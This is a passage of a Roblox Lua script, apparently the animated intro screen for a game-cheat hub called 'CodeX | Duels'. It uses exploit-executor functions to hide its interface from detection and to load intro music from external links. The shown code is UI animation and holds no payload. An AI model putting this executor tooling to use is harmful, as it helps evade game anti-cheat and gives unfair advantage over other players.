        TweenService:Create(underline,TweenInfo.new(.55,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Size=UDim2.fromOffset(148,2)}):Play()
        task.wait(1.25); TweenService:Create(title,TweenInfo.new(.38,Enum.EasingStyle.Quint,Enum.EasingDirection.In),{Position=UDim2.new(.5,0,.42,0),TextTransparency=1,TextStrokeTransparency=1}):Play()
        TweenService:Create(underline,TweenInfo.new(.3,Enum.EasingStyle.Quint,Enum.EasingDirection.In),{Size=UDim2.fromOffset(0,2),BackgroundTransparency=1}):Play()
        task.wait(.4); pcall(function() introGui:Destroy() end)
    end)
end

-- ======================== CodeX | Duels INTRO ========================
-- A clean system-style intro with a custom CodeX emblem; no dice artwork.
if false then
    task.spawn(function()
        -- Legacy intro block retained disabled; the active intro runs for 10 seconds.
        local INTRO_DURATION=10
        local VISUAL_RUN_TIME=INTRO_DURATION-1.15
        local introStarted=tick()
        task.wait(0.18)

        local introGui=Instance.new("ScreenGui")
        introGui.Name="CodeXCCLaunchIntro"
        introGui.ResetOnSpawn=false
        introGui.IgnoreGuiInset=true
        introGui.DisplayOrder=9999
        introGui.ZIndexBehavior=Enum.ZIndexBehavior.Sibling
        pcall(function() if syn and syn.protect_gui then syn.protect_gui(introGui) end end)
        if not pcall(function() introGui.Parent=game:GetService("CoreGui") end) then
            introGui.Parent=player:WaitForChild("PlayerGui")
        end

        local stage=Instance.new("CanvasGroup",introGui)
        stage.Size=UDim2.fromScale(1,1)
        stage.BackgroundTransparency=1
        stage.GroupTransparency=1
        stage.ClipsDescendants=true
        local introSkipped=false
        local scannerConn=nil

        -- CodeXCC-style skip control in the top-right corner.
        local skipIntro=Instance.new("TextButton",stage)
        skipIntro.AnchorPoint=Vector2.new(1,0)
        skipIntro.Position=UDim2.new(1,-24,0,18)
        skipIntro.Size=UDim2.fromOffset(118,30)
         skipIntro.BackgroundColor3=Color3.fromRGB(20,20,24)
        skipIntro.BackgroundTransparency=.12
        skipIntro.BorderSizePixel=0
        skipIntro.Text="SKIP INTRO  ›"
         skipIntro.TextColor3=INTRO_TEXT_COLOR
        skipIntro.Font=Enum.Font.GothamBlack
        skipIntro.TextSize=10
        skipIntro.AutoButtonColor=false
        skipIntro.ZIndex=30
        Instance.new("UICorner",skipIntro).CornerRadius=UDim.new(0,7)
        local skipStroke=Instance.new("UIStroke",skipIntro)
         skipStroke.Color=Color3.fromRGB(92,94,104)
        skipStroke.Thickness=1
        skipIntro.MouseEnter:Connect(function()
             TweenService:Create(skipIntro,TweenInfo.new(.16),{BackgroundColor3=Color3.fromRGB(34,35,42),BackgroundTransparency=0}):Play()
             TweenService:Create(skipStroke,TweenInfo.new(.16),{Color=INTRO_TEXT_COLOR}):Play()
        end)
        skipIntro.MouseLeave:Connect(function()
             TweenService:Create(skipIntro,TweenInfo.new(.2),{BackgroundColor3=Color3.fromRGB(20,20,24),BackgroundTransparency=.12}):Play()
             TweenService:Create(skipStroke,TweenInfo.new(.2),{Color=Color3.fromRGB(92,94,104)}):Play()
        end)
        skipIntro.MouseButton1Click:Connect(function()
            if introSkipped then return end
            introSkipped=true
            if scannerConn then pcall(function() scannerConn:Disconnect() end) end
            pcall(function() introGui:Destroy() end)
        end)

        local backdrop=Instance.new("Frame",stage)
        backdrop.Size=UDim2.fromScale(1,1)
        backdrop.BackgroundColor3=Color3.fromRGB(4,5,12)
        backdrop.BorderSizePixel=0
        local backdropGrad=Instance.new("UIGradient",backdrop)
        backdropGrad.Color=ColorSequence.new({
            ColorSequenceKeypoint.new(0,Color3.fromRGB(4,5,12)),
            ColorSequenceKeypoint.new(.5,Color3.fromRGB(16,18,38)),
            ColorSequenceKeypoint.new(1,Color3.fromRGB(3,4,10))
        })
        backdropGrad.Rotation=115

        local ringOuter=Instance.new("Frame",stage)
        ringOuter.AnchorPoint=Vector2.new(.5,.5)
        ringOuter.Position=UDim2.fromScale(.5,.43)
        ringOuter.Size=UDim2.fromOffset(230,230)
        ringOuter.BackgroundTransparency=1
        ringOuter.BorderSizePixel=0
        ringOuter.ZIndex=3
        Instance.new("UICorner",ringOuter).CornerRadius=UDim.new(1,0)
        local ringOuterStroke=Instance.new("UIStroke",ringOuter)
        ringOuterStroke.Color=_GACC.accentDark
        ringOuterStroke.Thickness=1.2
        ringOuterStroke.Transparency=.3

        local ringInner=Instance.new("Frame",stage)
        ringInner.AnchorPoint=Vector2.new(.5,.5)
        ringInner.Position=UDim2.fromScale(.5,.43)
        ringInner.Size=UDim2.fromOffset(170,170)
        ringInner.BackgroundTransparency=1
        ringInner.BorderSizePixel=0
        ringInner.ZIndex=4
        Instance.new("UICorner",ringInner).CornerRadius=UDim.new(1,0)
        local ringInnerStroke=Instance.new("UIStroke",ringInner)
        ringInnerStroke.Color=_GACC.accent
        ringInnerStroke.Thickness=2
        ringInnerStroke.Transparency=.16

        local emblem=Instance.new("Frame",stage)
        emblem.AnchorPoint=Vector2.new(.5,.5)
        emblem.Position=UDim2.fromScale(.5,.43)
        emblem.Size=UDim2.fromOffset(112,112)
        emblem.BackgroundColor3=Color3.fromRGB(8,10,22)
        emblem.BackgroundTransparency=.08
        emblem.BorderSizePixel=0
        emblem.ZIndex=5
        Instance.new("UICorner",emblem).CornerRadius=UDim.new(1,0)
        local emblemStroke=Instance.new("UIStroke",emblem)
        emblemStroke.Color=_GACC.accent
        emblemStroke.Thickness=2.4
        emblemStroke.Transparency=.05
        local emblemGrad=Instance.new("UIGradient",emblem)
        emblemGrad.Color=ColorSequence.new(Color3.fromRGB(37,42,76),Color3.fromRGB(6,8,18))
        emblemGrad.Rotation=35

        -- Scanner beam passes through the full middle of the circle.
        local scannerGlow=Instance.new("Frame",stage)
        scannerGlow.AnchorPoint=Vector2.new(.5,.5)
        scannerGlow.Position=UDim2.fromScale(.5,.43)
        scannerGlow.Size=UDim2.fromOffset(13,210)
        scannerGlow.BackgroundColor3=_GACC.accent
        scannerGlow.BackgroundTransparency=.82
        scannerGlow.BorderSizePixel=0
        scannerGlow.Rotation=-90
        scannerGlow.ZIndex=7
        Instance.new("UICorner",scannerGlow).CornerRadius=UDim.new(1,0)

        local scannerBeam=Instance.new("Frame",stage)
        scannerBeam.AnchorPoint=Vector2.new(.5,.5)
        scannerBeam.Position=UDim2.fromScale(.5,.43)
        scannerBeam.Size=UDim2.fromOffset(3,210)
        scannerBeam.BackgroundColor3=Color3.fromRGB(245,247,255)
        scannerBeam.BackgroundTransparency=.08
        scannerBeam.BorderSizePixel=0
        scannerBeam.Rotation=-90
        scannerBeam.ZIndex=8
        Instance.new("UICorner",scannerBeam).CornerRadius=UDim.new(1,0)

        local scannerCore=Instance.new("Frame",stage)
        scannerCore.AnchorPoint=Vector2.new(.5,.5)
        scannerCore.Position=UDim2.fromScale(.5,.43)
        scannerCore.Size=UDim2.fromOffset(8,8)
        scannerCore.BackgroundColor3=_GACC.accent
        scannerCore.BorderSizePixel=0
        scannerCore.ZIndex=9
        Instance.new("UICorner",scannerCore).CornerRadius=UDim.new(1,0)

        -- Threats appear as the rotating radar reaches them: a red return,
        -- its source name, then an explicit elimination confirmation.
        local radarTargets={"Irish Hub","Miro Hub","Ace Duels","Candy Hub","Calcium","Space Hub","Envy Hub"}
        -- These are pixel offsets from the radar's actual center, not
        -- screen-scale offsets. Every return therefore stays inside the
        -- 260px outer scan circle on every resolution.
        local radarPositions={{-62,-42},{48,-58},{72,-4},{38,62},{-48,58},{-76,6},{-8,-78}}
        local function scanRadarTarget(delayTime,targetName,offset)
            task.delay(delayTime,function()
                if not stage.Parent then return end
                local radarPosition=UDim2.new(.5,offset[1],.43,offset[2])
                local red=Color3.fromRGB(255,54,72)
                local ping=Instance.new("Frame",stage)
                ping.AnchorPoint=Vector2.new(.5,.5)
                ping.Position=radarPosition
                ping.Size=UDim2.fromOffset(7,7)
                ping.BackgroundColor3=red
                ping.BackgroundTransparency=1
                ping.BorderSizePixel=0
                ping.ZIndex=10
                Instance.new("UICorner",ping).CornerRadius=UDim.new(1,0)
                local pingStroke=Instance.new("UIStroke",ping)
                pingStroke.Color=Color3.fromRGB(255,180,185);pingStroke.Thickness=1.4;pingStroke.Transparency=1
                local nameTag=Instance.new("TextLabel",stage)
                nameTag.AnchorPoint=Vector2.new(.5,.5)
                nameTag.Position=radarPosition
                nameTag.Size=UDim2.fromOffset(126,18)
                nameTag.BackgroundTransparency=1
                nameTag.Text="  "..string.upper(targetName)
                nameTag.TextColor3=red
                nameTag.TextStrokeColor3=Color3.fromRGB(38,0,5)
                nameTag.TextStrokeTransparency=.28
                nameTag.TextTransparency=1
                nameTag.Font=Enum.Font.GothamBlack
                nameTag.TextSize=10
                nameTag.TextXAlignment=Enum.TextXAlignment.Left
                nameTag.ZIndex=10
                local pulse=Instance.new("Frame",stage)
                pulse.AnchorPoint=Vector2.new(.5,.5)
                pulse.Position=radarPosition
                pulse.Size=UDim2.fromOffset(9,9)
                pulse.BackgroundTransparency=1
                pulse.BorderSizePixel=0
                pulse.ZIndex=9
                Instance.new("UICorner",pulse).CornerRadius=UDim.new(1,0)
                local pulseStroke=Instance.new("UIStroke",pulse)
                pulseStroke.Color=red;pulseStroke.Thickness=1.2;pulseStroke.Transparency=.1
                TweenService:Create(ping,TweenInfo.new(.15),{BackgroundTransparency=0}):Play()
                TweenService:Create(pingStroke,TweenInfo.new(.15),{Transparency=.05}):Play()
                TweenService:Create(nameTag,TweenInfo.new(.16),{TextTransparency=0}):Play()
                TweenService:Create(pulse,TweenInfo.new(.6,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),{Size=UDim2.fromOffset(42,42)}):Play()
                TweenService:Create(pulseStroke,TweenInfo.new(.6),{Transparency=1}):Play()
                task.wait(.82)
                if not nameTag.Parent then return end
                nameTag.Text="  ELIMINATED // "..string.upper(targetName)
                nameTag.TextColor3=Color3.fromRGB(255,112,122)
                task.wait(.42)
                TweenService:Create(ping,TweenInfo.new(.28),{BackgroundTransparency=1}):Play()
                TweenService:Create(pingStroke,TweenInfo.new(.28),{Transparency=1}):Play()
                TweenService:Create(nameTag,TweenInfo.new(.28),{TextTransparency=1,TextStrokeTransparency=1}):Play()
                task.delay(.32,function()
                    pcall(function() ping:Destroy();pulse:Destroy();nameTag:Destroy() end)
                end)
            end)
        end
        for index,targetName in ipairs(radarTargets) do
            scanRadarTarget(.8+(index-1)*1.52,targetName,radarPositions[index])
        end

        local loadingLabel=Instance.new("TextLabel",stage)
        loadingLabel.AnchorPoint=Vector2.new(.5,.5)
        loadingLabel.Position=UDim2.fromScale(.5,.815)
        loadingLabel.Size=UDim2.fromOffset(250,22)
        loadingLabel.BackgroundTransparency=1
        loadingLabel.Text="LOADING CODEX CORE"
        loadingLabel.TextColor3=_GACC.accent
        loadingLabel.Font=Enum.Font.GothamBlack
        loadingLabel.TextSize=14
        loadingLabel.TextTransparency=1
        loadingLabel.ZIndex=8

        local loadingPct=Instance.new("TextLabel",stage)
        loadingPct.AnchorPoint=Vector2.new(.5,.5)
        loadingPct.Position=UDim2.fromScale(.5,.855)
        loadingPct.Size=UDim2.fromOffset(250,20)
        loadingPct.BackgroundTransparency=1
        loadingPct.Text="0%"
        loadingPct.TextColor3=Color3.fromRGB(190,195,214)
        loadingPct.Font=Enum.Font.GothamBold
        loadingPct.TextSize=12
        loadingPct.TextTransparency=1
        loadingPct.ZIndex=8

        local loadingTrack=Instance.new("Frame",stage)
        loadingTrack.AnchorPoint=Vector2.new(.5,.5)
        loadingTrack.Position=UDim2.fromScale(.5,.89)
        loadingTrack.Size=UDim2.fromOffset(310,5)
        loadingTrack.BackgroundColor3=Color3.fromRGB(31,34,52)
        loadingTrack.BackgroundTransparency=.12
        loadingTrack.BorderSizePixel=0
        loadingTrack.ZIndex=8
        Instance.new("UICorner",loadingTrack).CornerRadius=UDim.new(1,0)

        local loadingFill=Instance.new("Frame",loadingTrack)
        loadingFill.Size=UDim2.new(0,0,1,0)
        loadingFill.BackgroundColor3=_GACC.accent
        loadingFill.BorderSizePixel=0
        loadingFill.ZIndex=9
        Instance.new("UICorner",loadingFill).CornerRadius=UDim.new(1,0)
        local loadingGrad=Instance.new("UIGradient",loadingFill)
        loadingGrad.Color=_gAccentGrad(0)

        local function shootStar(delayTime,y,duration,length)
            task.delay(delayTime,function()
                if not stage.Parent then return end
                local star=Instance.new("Frame",stage)
                star.AnchorPoint=Vector2.new(.5,.5)
                star.Position=UDim2.new(-.12,0,y,0)
                star.Size=UDim2.fromOffset(5,5)
                star.BackgroundColor3=Color3.fromRGB(245,247,255)
                star.BorderSizePixel=0
                star.Rotation=-25
                star.ZIndex=4
                Instance.new("UICorner",star).CornerRadius=UDim.new(1,0)
                local trail=Instance.new("Frame",star)
                trail.AnchorPoint=Vector2.new(1,.5)
                trail.Position=UDim2.new(0,0,.5,0)
                trail.Size=UDim2.fromOffset(length,2)
                trail.BackgroundColor3=_GACC.accent
                trail.BackgroundTransparency=.32
                trail.BorderSizePixel=0
                trail.ZIndex=3
                Instance.new("UICorner",trail).CornerRadius=UDim.new(1,0)
                TweenService:Create(star,TweenInfo.new(duration,Enum.EasingStyle.Quint,Enum.EasingDirection.In),{
                    Position=UDim2.new(1.12,0,y+.22,0),BackgroundTransparency=1
                }):Play()
                TweenService:Create(trail,TweenInfo.new(duration,Enum.EasingStyle.Quint,Enum.EasingDirection.In),{
                    BackgroundTransparency=1
                }):Play()
                task.delay(duration+.1,function() pcall(function() star:Destroy() end) end)
            end)
        end
        shootStar(.75,.18,1.35,34)
        shootStar(2.25,.72,1.5,46)
        shootStar(4.15,.31,1.25,28)
        shootStar(6.2,.84,1.65,52)
        shootStar(8.55,.22,1.4,38)
        shootStar(10.7,.68,1.5,44)
        shootStar(12.0,.42,1.1,30)

        local eyebrow=Instance.new("TextLabel",stage)
        eyebrow.AnchorPoint=Vector2.new(.5,.5)
        eyebrow.Position=UDim2.fromScale(.5,.14)
        eyebrow.Size=UDim2.fromOffset(520,30)
        eyebrow.BackgroundTransparency=1
        eyebrow.Text="CODEX | DUELS // INITIALIZATION"
        eyebrow.TextColor3=_GACC.accent
        eyebrow.Font=Enum.Font.GothamBold
        eyebrow.TextSize=18
        eyebrow.TextTransparency=1
        eyebrow.ZIndex=7

        local title=Instance.new("TextLabel",stage)
        title.AnchorPoint=Vector2.new(.5,.5)
        title.Position=UDim2.fromScale(.5,.65)
        title.Size=UDim2.fromOffset(600,78)
        title.BackgroundTransparency=1
        title.Text="CodeX | Duels"
        title.TextColor3=Color3.fromRGB(245,247,255)
        title.Font=Enum.Font.GothamBlack
        title.TextSize=58
        title.TextScaled=false
        title.TextTransparency=1
        title.TextStrokeColor3=Color3.fromRGB(0,0,0)
        title.TextStrokeTransparency=1
        title.ZIndex=7

        local subtitle=Instance.new("TextLabel",stage)
        subtitle.AnchorPoint=Vector2.new(.5,.5)
        subtitle.Position=UDim2.fromScale(.5,.735)
        subtitle.Size=UDim2.fromOffset(720,36)
        subtitle.BackgroundTransparency=1
        subtitle.Text="CodeX | Duels  •  PRIVATE CONTROL INTERFACE"
        subtitle.TextColor3=Color3.fromRGB(225,230,244)
        subtitle.Font=Enum.Font.GothamBlack
        subtitle.TextSize=18
        subtitle.TextScaled=false
        subtitle.TextStrokeColor3=Color3.fromRGB(3,4,10)
        subtitle.TextStrokeTransparency=.75
        subtitle.TextWrapped=false
        subtitle.TextTransparency=1
        subtitle.ZIndex=7

        TweenService:Create(stage,TweenInfo.new(.5,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{GroupTransparency=0}):Play()
        TweenService:Create(ringOuter,TweenInfo.new(.75,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Size=UDim2.fromOffset(260,260),Rotation=180}):Play()
        TweenService:Create(ringInner,TweenInfo.new(.65,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Size=UDim2.fromOffset(190,190),Rotation=-140}):Play()
        TweenService:Create(emblem,TweenInfo.new(.7,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Size=UDim2.fromOffset(128,128)}):Play()
        TweenService:Create(eyebrow,TweenInfo.new(.45),{TextTransparency=0}):Play()
        task.wait(.55)
        TweenService:Create(title,TweenInfo.new(.5,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Position=UDim2.fromScale(.5,.62),TextTransparency=0,TextStrokeTransparency=.75}):Play()
        TweenService:Create(subtitle,TweenInfo.new(.45,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Position=UDim2.fromScale(.5,.70),TextTransparency=0}):Play()
        TweenService:Create(loadingLabel,TweenInfo.new(.4),{TextTransparency=0}):Play()
        TweenService:Create(loadingPct,TweenInfo.new(.4),{TextTransparency=0}):Play()
        TweenService:Create(loadingTrack,TweenInfo.new(.4),{BackgroundTransparency=.12}):Play()
        TweenService:Create(ringOuterStroke,TweenInfo.new(.7),{Transparency=.72}):Play()
        TweenService:Create(ringInnerStroke,TweenInfo.new(.7),{Transparency=.48}):Play()
        scannerConn=RunService.RenderStepped:Connect(function()
            if introSkipped or not stage.Parent then return end
            local progress=math.clamp((tick()-introStarted)/VISUAL_RUN_TIME,0,1)
            scannerBeam.Rotation=-90+(progress*720)
            scannerGlow.Rotation=-90+(progress*720)
            loadingFill.Size=UDim2.new(progress,0,1,0)
            loadingPct.Text=math.floor(progress*100).."%"
            loadingGrad.Offset=Vector2.new(math.sin(tick()*.65)*.35,0)
            scannerCore.BackgroundTransparency=.08+math.abs(math.sin(tick()*5))*.35
        end)
        while not introSkipped and tick()-introStarted<VISUAL_RUN_TIME do task.wait(.05) end
        if introSkipped then return end
        -- Feature initialization can continue after the visual timeline.
        -- Wait here instead of destroying the intro and leaving a blank gap.
        while not introSkipped and not guiReady do task.wait(.03) end
        if introSkipped then return end
        TweenService:Create(stage,TweenInfo.new(.55,Enum.EasingStyle.Quint,Enum.EasingDirection.In),{GroupTransparency=1}):Play()
        task.wait(.6)
        pcall(function() scannerConn:Disconnect() end)
        pcall(function() introGui:Destroy() end)
    end)
end
end -- disabled legacy intro

-- NEXTHUB-inspired CodeX intro: monochrome, per-letter motion, particles,
-- title/Discord shimmer, and a loading bar synchronized to the supplied track.
local CODEX_INTRO_FALLBACK_DURATION=13.20
local CODEX_INTRO_SONGS={
    {name="Song 1",url="https://files.catbox.moe/13pu9t.mp3",file="CodeXDuelsIntro13pu9t.mp3",startAt=0},
    {name="Song 2",url="https://files.catbox.moe/peucol.mp3",file="CodeXDuelsIntroPeucol.mp3",startAt=1},
    {name="Song 3",url="https://files.catbox.moe/rgkoao.mp3",file="CodeXDuelsIntroRgkoao.mp3",startAt=0},
    {name="Song 4",url="https://files.catbox.moe/o249if.mp3",file="CodeXDuelsIntroO249if.mp3",startAt=0},
    {name="Song 5",url="https://files.catbox.moe/e00o7o.mp3",file="CodeXDuelsIntroE00o7o.mp3",startAt=0},
    {name="Song 6",url="https://files.catbox.moe/gbuo9n.mp3",file="CodeXDuelsIntroGbuo9n.mp3",startAt=0},
}

task.spawn(function()
    if not introSoundEnabled then guiReady=true;return end
    local SoundService=game:GetService("SoundService")
    local ContentProvider=game:GetService("ContentProvider")
    local CoreGui=game:GetService("CoreGui")
    local introSound=nil
    local introDuration=CODEX_INTRO_FALLBACK_DURATION
    local introFinished=false
    local selectedSong=CODEX_INTRO_SONGS[math.clamp(introSongIndex,1,#CODEX_INTRO_SONGS)] or CODEX_INTRO_SONGS[1]

    local soundOk,soundId=pcall(function()
        if not (isfile and isfile(selectedSong.file)) then
            assert(writefile and game.HttpGet,"local asset functions unavailable")
        end
        local resolver=getcustomasset or getsynasset
        assert(type(resolver)=="function","custom asset resolver unavailable")
        return resolver(selectedSong.file)
    end)
    if soundOk then
        introSound=Instance.new("Sound")
        introSound.Name="CodeXDuelsIntroSound"
        introSound.SoundId=soundId
        introSound.Volume=1
        introSound.Parent=SoundService
        pcall(function() ContentProvider:PreloadAsync({introSound}) end)
        introSound.Ended:Connect(function()
            if introFinished or not introSound.Parent then return end
            introSound.TimePosition=selectedSong.startAt or 0
            introSound:Play()
        end)
    end

    local old=CoreGui:FindFirstChild("CODEX_DUELS_INTRO")
    if old then old:Destroy() end
    local introGui=Instance.new("ScreenGui")
    introGui.Name="CODEX_DUELS_INTRO"
    introGui.ResetOnSpawn=false
    introGui.IgnoreGuiInset=true
    introGui.DisplayOrder=10000
    introGui.ZIndexBehavior=Enum.ZIndexBehavior.Sibling
    pcall(function() if syn and syn.protect_gui then syn.protect_gui(introGui) end end)
    if not pcall(function() introGui.Parent=CoreGui end) then
        introGui.Parent=player:WaitForChild("PlayerGui")
    end

    local function finishIntro()
        if introFinished then return end
        introFinished=true
        if introSound then pcall(function() introSound:Stop();introSound:Destroy() end) end
        pcall(function() introGui:Destroy() end)
    end

    local skipIntro=Instance.new("TextButton",introGui)
    skipIntro.AnchorPoint=Vector2.new(1,0)
    skipIntro.Position=UDim2.new(1,-18,0,18)
    skipIntro.Size=UDim2.fromOffset(118,34)
    skipIntro.BackgroundColor3=Color3.fromRGB(16,16,16)
    skipIntro.BackgroundTransparency=.08
    skipIntro.BorderSizePixel=0
    skipIntro.Text="SKIP INTRO  ›"
    skipIntro.TextColor3=Color3.fromRGB(240,240,240)
    skipIntro.Font=Enum.Font.GothamBlack
    skipIntro.TextSize=10
    skipIntro.AutoButtonColor=false
    skipIntro.ZIndex=100
    Instance.new("UICorner",skipIntro).CornerRadius=UDim.new(0,8)
    local skipStroke=Instance.new("UIStroke",skipIntro)
    skipStroke.Color=Color3.fromRGB(115,115,115)
    skipStroke.Thickness=1
    skipStroke.Transparency=.15
    skipIntro.MouseEnter:Connect(function()
        TweenService:Create(skipIntro,TweenInfo.new(.16),{
            BackgroundColor3=Color3.fromRGB(240,240,240),TextColor3=Color3.fromRGB(10,10,10)
        }):Play()
        TweenService:Create(skipStroke,TweenInfo.new(.16),{Color=Color3.fromRGB(255,255,255)}):Play()
    end)
    skipIntro.MouseLeave:Connect(function()
        TweenService:Create(skipIntro,TweenInfo.new(.18),{
            BackgroundColor3=Color3.fromRGB(16,16,16),TextColor3=Color3.fromRGB(240,240,240)
        }):Play()
        TweenService:Create(skipStroke,TweenInfo.new(.18),{Color=Color3.fromRGB(115,115,115)}):Play()
    end)
    skipIntro.MouseButton1Click:Connect(finishIntro)

    local bg=Instance.new("Frame",introGui)
    bg.Size=UDim2.fromScale(1,1)
    bg.BackgroundColor3=Color3.fromRGB(0,0,0)
    bg.BackgroundTransparency=1
    bg.BorderSizePixel=0
    bg.ClipsDescendants=true
    local bgGradient=Instance.new("UIGradient",bg)
    bgGradient.Color=ColorSequence.new({
        ColorSequenceKeypoint.new(0,Color3.fromRGB(0,0,0)),
        ColorSequenceKeypoint.new(.5,Color3.fromRGB(30,30,30)),
        ColorSequenceKeypoint.new(1,Color3.fromRGB(3,3,3))
    })

    local wipeTop=Instance.new("Frame",introGui)
    wipeTop.Size=UDim2.new(1,0,.5,0);wipeTop.BackgroundColor3=Color3.new(0,0,0);wipeTop.BorderSizePixel=0;wipeTop.ZIndex=50
    local wipeBottom=Instance.new("Frame",introGui)
    wipeBottom.Size=UDim2.new(1,0,.5,0);wipeBottom.Position=UDim2.new(0,0,.5,0)
    wipeBottom.BackgroundColor3=Color3.new(0,0,0);wipeBottom.BorderSizePixel=0;wipeBottom.ZIndex=50

    for i=1,42 do
        local particle=Instance.new("Frame",bg)
        local size=math.random(2,6)
        local fallsFromTop=(i%3==0)
        particle.Size=UDim2.fromOffset(size,size)
        particle.Position=UDim2.new(math.random(),0,fallsFromTop and -.1 or 1.1,0)
        local shade=math.random(125,255)
        particle.BackgroundColor3=Color3.fromRGB(shade,shade,shade)
        particle.BackgroundTransparency=math.random(16,48)/100
        particle.BorderSizePixel=0
        particle.Rotation=45
        Instance.new("UICorner",particle).CornerRadius=UDim.new(1,0)
        task.spawn(function()
            while particle.Parent do
                local duration=math.random(24,50)/10
                TweenService:Create(particle,TweenInfo.new(duration,Enum.EasingStyle.Linear),{
                    Position=UDim2.new(particle.Position.X.Scale,0,fallsFromTop and 1.15 or -.15,0),BackgroundTransparency=1
                }):Play()
                task.wait(duration)
                if not particle.Parent then break end
                particle.Position=UDim2.new(math.random(),0,fallsFromTop and -.1 or 1.1,0)
                particle.BackgroundTransparency=math.random(16,48)/100
            end
        end)
    end

    for i=1,6 do
        local line=Instance.new("Frame",bg)
        line.Size=UDim2.fromOffset(math.random(100,260),1)
        line.Position=UDim2.new(1,0,math.random(),0)
        line.BackgroundColor3=Color3.fromRGB(220,220,220)
        line.BackgroundTransparency=.72
        line.BorderSizePixel=0
        Instance.new("UICorner",line).CornerRadius=UDim.new(1,0)
        TweenService:Create(line,TweenInfo.new(math.random(2,4),Enum.EasingStyle.Sine,Enum.EasingDirection.InOut,-1,true),{
            Position=UDim2.new(-.3,0,line.Position.Y.Scale,0)
        }):Play()
    end

    local titleHolder=Instance.new("Frame",bg)
    titleHolder.AnchorPoint=Vector2.new(.5,.5)
    titleHolder.Position=UDim2.fromScale(.5,.31)
    titleHolder.Size=UDim2.new(.92,0,.2,0)
    titleHolder.BackgroundTransparency=1
    titleHolder.ClipsDescendants=false
    titleHolder.Rotation=-7
    local holderScale=Instance.new("UIScale",titleHolder);holderScale.Scale=.6

    local glow=Instance.new("TextLabel",titleHolder)
    glow.Size=UDim2.fromScale(1,1);glow.BackgroundTransparency=1
    glow.Text="CodeX | Duels";glow.Font=Enum.Font.GothamBlack;glow.TextScaled=true
    glow.TextColor3=Color3.fromRGB(255,255,255);glow.TextTransparency=1
    glow.TextStrokeColor3=Color3.new(1,1,1);glow.TextStrokeTransparency=1;glow.ZIndex=1

    local logo=Instance.new("TextLabel",titleHolder)
    logo.Size=glow.Size;logo.Position=glow.Position;logo.AnchorPoint=glow.AnchorPoint
    logo.BackgroundTransparency=1;logo.Text="CodeX | Duels";logo.Font=Enum.Font.GothamBlack
    logo.TextScaled=true;logo.TextColor3=Color3.fromRGB(255,255,255)
    logo.TextStrokeColor3=Color3.new(0,0,0);logo.TextStrokeTransparency=.2
    logo.TextTransparency=1;logo.ZIndex=3

    local lettersContainer=Instance.new("Frame",titleHolder)
    lettersContainer.Size=UDim2.fromScale(1,1);lettersContainer.BackgroundTransparency=1;lettersContainer.ZIndex=2
    lettersContainer.Visible=false
    local list=Instance.new("UIListLayout",lettersContainer)
    list.FillDirection=Enum.FillDirection.Horizontal;list.HorizontalAlignment=Enum.HorizontalAlignment.Center
    list.VerticalAlignment=Enum.VerticalAlignment.Center;list.Padding=UDim.new(0,1);list.SortOrder=Enum.SortOrder.LayoutOrder
    local letters={}
    local titleText="CodeX | Duels"
    for index=1,#titleText do
        local character=titleText:sub(index,index)
        local isSpace=character==" "
        local isBar=character=="|"
        local cell=Instance.new("Frame",lettersContainer)
        cell.Size=UDim2.new(0,isSpace and 11 or (isBar and 15 or 38),1,0)
        cell.BackgroundTransparency=1;cell.LayoutOrder=index
        local scale=Instance.new("UIScale",cell)
        local label=Instance.new("TextLabel",cell)
        label.Size=UDim2.fromScale(1,1);label.BackgroundTransparency=1
        label.Text=isSpace and "" or character;label.Font=Enum.Font.GothamBlack;label.TextScaled=true
        label.TextColor3=Color3.fromRGB(245,245,245);label.TextStrokeColor3=Color3.new(0,0,0)
        label.TextStrokeTransparency=.2;label.TextTransparency=1
        table.insert(letters,{cell=cell,label=label,scale=scale,index=index})
    end

    local loadingText=Instance.new("TextLabel",bg)
    loadingText.AnchorPoint=Vector2.new(.5,.5);loadingText.Position=UDim2.fromScale(.5,.635)
    loadingText.Size=UDim2.fromOffset(320,22);loadingText.BackgroundTransparency=1
    loadingText.Text="LOADING CODEX DUELS";loadingText.Font=Enum.Font.GothamBold;loadingText.TextSize=12
    loadingText.TextColor3=Color3.fromRGB(215,215,215);loadingText.TextTransparency=1

    local barBack=Instance.new("Frame",bg)
    barBack.AnchorPoint=Vector2.new(.5,.5);barBack.Position=UDim2.fromScale(.5,.68)
    barBack.Size=UDim2.new(.34,0,0,4);barBack.BackgroundColor3=Color3.fromRGB(75,75,75)
    barBack.BackgroundTransparency=1;barBack.BorderSizePixel=0
    Instance.new("UICorner",barBack).CornerRadius=UDim.new(1,0)
    local barFill=Instance.new("Frame",barBack)
    barFill.Size=UDim2.new(0,0,1,0);barFill.BackgroundColor3=Color3.fromRGB(255,255,255);barFill.BorderSizePixel=0
    Instance.new("UICorner",barFill).CornerRadius=UDim.new(1,0)
    local barGradient=Instance.new("UIGradient",barFill)
    barGradient.Color=ColorSequence.new(Color3.fromRGB(120,120,120),Color3.fromRGB(255,255,255))

    local discord=Instance.new("TextLabel",bg)
    discord.AnchorPoint=Vector2.new(.5,.5);discord.Position=UDim2.fromScale(.5,.73)
    discord.Size=UDim2.fromOffset(360,28);discord.BackgroundTransparency=1
    discord.Text="discord.gg/codexduels";discord.Font=Enum.Font.GothamBold;discord.TextSize=18
    discord.TextColor3=Color3.fromRGB(235,235,235);discord.TextTransparency=1
    local discordShimmer=Instance.new("UIGradient",discord)
    discordShimmer.Color=ColorSequence.new({
        ColorSequenceKeypoint.new(0,Color3.fromRGB(115,115,115)),
        ColorSequenceKeypoint.new(.5,Color3.fromRGB(255,255,255)),
        ColorSequenceKeypoint.new(1,Color3.fromRGB(115,115,115))
    })
    discordShimmer.Offset=Vector2.new(-1,0)

    local glowShimmer=Instance.new("UIGradient",glow)
    glowShimmer.Color=discordShimmer.Color;glowShimmer.Offset=Vector2.new(-1,0)
    local logoShimmer=Instance.new("UIGradient",logo)
    logoShimmer.Color=discordShimmer.Color;logoShimmer.Offset=Vector2.new(-1,0)

    if introSound then pcall(function()
        introSound:Play()
        introSound.TimePosition=selectedSong.startAt or 0
    end) end
    local started=tick()
